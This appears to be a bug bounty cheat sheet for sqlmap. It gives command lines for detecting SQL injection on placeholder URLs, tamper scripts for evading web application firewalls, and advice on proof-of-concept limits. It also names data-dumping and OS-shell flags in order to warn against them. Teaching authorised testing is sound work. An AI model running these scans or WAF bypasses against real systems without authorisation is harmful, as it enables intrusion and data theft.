# sqlmap — SQL Injection Testing for Bug Bounty

Automated SQL injection detection and exploitation. Use responsibly in bug bounty context.

---

## Installation
```bash
pip3 install sqlmap
# or
git clone https://github.com/sqlmapproject/sqlmap.git
```

---

## Basic Usage

```bash
# Test URL with parameter
sqlmap -u "https://target.com/search?q=test" --batch

# Test from Burp request file
sqlmap -r request.txt --batch

# Test POST data
sqlmap -u "https://target.com/login" --data="username=admin&password=test" --batch

# Test specific parameter
sqlmap -u "https://target.com/page?id=1&sort=name" -p id --batch

# With cookies/auth
sqlmap -u "https://target.com/api/user?id=1" --cookie="session=abc123" --batch
```

---

## Key Flags

| Flag | Description |
|---|---|
| `-u` | Target URL with parameter |
| `-r` | Request file (from Burp: right-click → Save item) |
| `--data` | POST data |
| `-p` | Specific parameter to test |
| `--cookie` | Session cookie |
| `--batch` | Non-interactive mode (auto defaults) |
| `--level` | Test level 1-5 (default 1, higher = more tests) |
| `--risk` | Risk level 1-3 (default 1, higher = more aggressive) |
| `--technique` | SQLi techniques: B(oolean), E(rror), U(nion), S(tacked), T(ime) |
| `--threads` | Concurrent threads |
| `--proxy` | Use proxy (e.g., `http://127.0.0.1:8080` for Burp) |
| `--random-agent` | Random User-Agent header |
| `--tamper` | Tamper scripts for WAF bypass |

---

## Bug Bounty Safe Testing

### Proof of Concept Only (Recommended)
```bash
# Detect SQLi and get database version — sufficient for PoC
sqlmap -u "https://target.com/page?id=1" --batch --banner

# Get current database name
sqlmap -u "https://target.com/page?id=1" --batch --current-db

# List databases (names only, no data)
sqlmap -u "https://target.com/page?id=1" --batch --dbs

# List tables (names only)
sqlmap -u "https://target.com/page?id=1" --batch -D dbname --tables
```

### What NOT to do in bug bounty
- Do NOT use `--dump` to extract actual data
- Do NOT use `--os-shell` or `--os-cmd`
- Do NOT use `--file-read` or `--file-write`
- Stop at proving the vulnerability exists — don't exfiltrate

---

## Detection Profiles

```bash
# Quick detection
sqlmap -u "https://target.com/page?id=1" --batch --level 1 --risk 1

# Thorough detection
sqlmap -u "https://target.com/page?id=1" --batch --level 3 --risk 2

# Maximum detection (slow, noisy)
sqlmap -u "https://target.com/page?id=1" --batch --level 5 --risk 3

# Specific technique
sqlmap -u "https://target.com/page?id=1" --batch --technique=BT  # Boolean + Time-based
```

---

## WAF Bypass

```bash
# Common tamper scripts
sqlmap -u "URL" --tamper=space2comment --batch
sqlmap -u "URL" --tamper=between --batch
sqlmap -u "URL" --tamper=randomcase --batch

# Multiple tamper scripts
sqlmap -u "URL" --tamper=space2comment,between,randomcase --batch

# With random agent and delay
sqlmap -u "URL" --random-agent --delay=2 --batch
```

---

## From Burp to sqlmap

1. In Burp: right-click request → "Copy to file" or "Save item"
2. Run sqlmap with the saved request:
```bash
sqlmap -r saved_request.txt --batch --banner
```

---

## Tips

- Always use `--batch` to avoid interactive prompts
- Start with `--level 1 --risk 1`, escalate only if needed
- Use `--proxy http://127.0.0.1:8080` to see requests in Burp
- For bug bounty: `--banner` and `--current-db` is sufficient proof
- Never dump actual user data — proving access is enough
- Use `--random-agent` to avoid detection by User-Agent filters
- Save output: `--output-dir=/path/to/save`
- Manual testing often finds SQLi that sqlmap misses (especially in JSON/GraphQL)
